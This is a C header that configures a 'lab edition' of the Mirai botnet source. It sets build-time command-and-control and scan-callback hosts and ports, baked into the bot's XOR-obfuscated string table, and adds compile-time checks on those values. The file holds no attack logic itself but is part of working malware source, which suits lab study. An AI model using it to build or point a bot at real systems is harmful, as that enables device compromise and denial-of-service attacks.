#pragma once

/*
 * Build-time configuration for the lab edition.
 *
 * All endpoints are baked into the binary at compile time and are encoded into
 * the existing XOR-obfuscated table in table_init(). No plaintext copy is kept
 * in a global after table_init() returns.
 *
 *   -DMIRAI_CNC_HOST='"10.0.0.5"'          (string literal, 1..255 chars)
 *   -DMIRAI_CNC_PORT=23                   (1..65535)
 *   -DMIRAI_SCAN_CALLBACK_HOST='"10.0.0.5"' (string literal, 1..255 chars)
 *   -DMIRAI_SCAN_CALLBACK_PORT=48101       (1..65535)
 *
 * Host values may be either a dotted-quad IPv4 literal or a DNS name that the
 * bot resolves via resolv.c. Length checks require a string literal so the
 * preprocessor/compiler can verify them at build time.
 */

#include <stdint.h>

#ifndef MIRAI_CNC_HOST
#define MIRAI_CNC_HOST "127.0.0.1"
#endif
#ifndef MIRAI_CNC_PORT
#define MIRAI_CNC_PORT 23
#endif
#ifndef MIRAI_SCAN_CALLBACK_HOST
#define MIRAI_SCAN_CALLBACK_HOST "127.0.0.1"
#endif
#ifndef MIRAI_SCAN_CALLBACK_PORT
#define MIRAI_SCAN_CALLBACK_PORT 48101
#endif

/* Default loopback + 48101 collides with the loader callback; keep local
 * single-instance detection on its own port. */
#ifndef MIRAI_SINGLE_INSTANCE_PORT
#define MIRAI_SINGLE_INSTANCE_PORT 48102
#endif

#define MIRAI_CFG_HOST_MAX 255

/* Ports: integer constant expressions, validated by the preprocessor. */
#if (MIRAI_CNC_PORT) < 1 || (MIRAI_CNC_PORT) > 65535
#error "MIRAI_CNC_PORT must be an integer in 1..65535"
#endif
#if (MIRAI_SCAN_CALLBACK_PORT) < 1 || (MIRAI_SCAN_CALLBACK_PORT) > 65535
#error "MIRAI_SCAN_CALLBACK_PORT must be an integer in 1..65535"
#endif
#if (MIRAI_SINGLE_INSTANCE_PORT) < 1 || (MIRAI_SINGLE_INSTANCE_PORT) > 65535
#error "MIRAI_SINGLE_INSTANCE_PORT must be an integer in 1..65535"
#endif

/* Host strings: sizeof includes the NUL terminator, so length 1..255 maps to
 * sizeof 2..256. A typedef with a negative array size is a hard compile error
 * in C99 (no static_assert dependency). */
#define MIRAI_CFG_CONCAT2_(a, b) a ## b
#define MIRAI_CFG_CONCAT_(a, b) MIRAI_CFG_CONCAT2_(a, b)
#define MIRAI_CFG_HOST_ASSERT(tag, lit) \
    typedef char MIRAI_CFG_CONCAT_(mirai_cfg_host_len_, tag) \
        [(sizeof(lit) >= 2 && sizeof(lit) <= (MIRAI_CFG_HOST_MAX + 1)) ? 1 : -1]

MIRAI_CFG_HOST_ASSERT(cnc, MIRAI_CNC_HOST);
MIRAI_CFG_HOST_ASSERT(cb, MIRAI_SCAN_CALLBACK_HOST);

#undef MIRAI_CFG_HOST_ASSERT
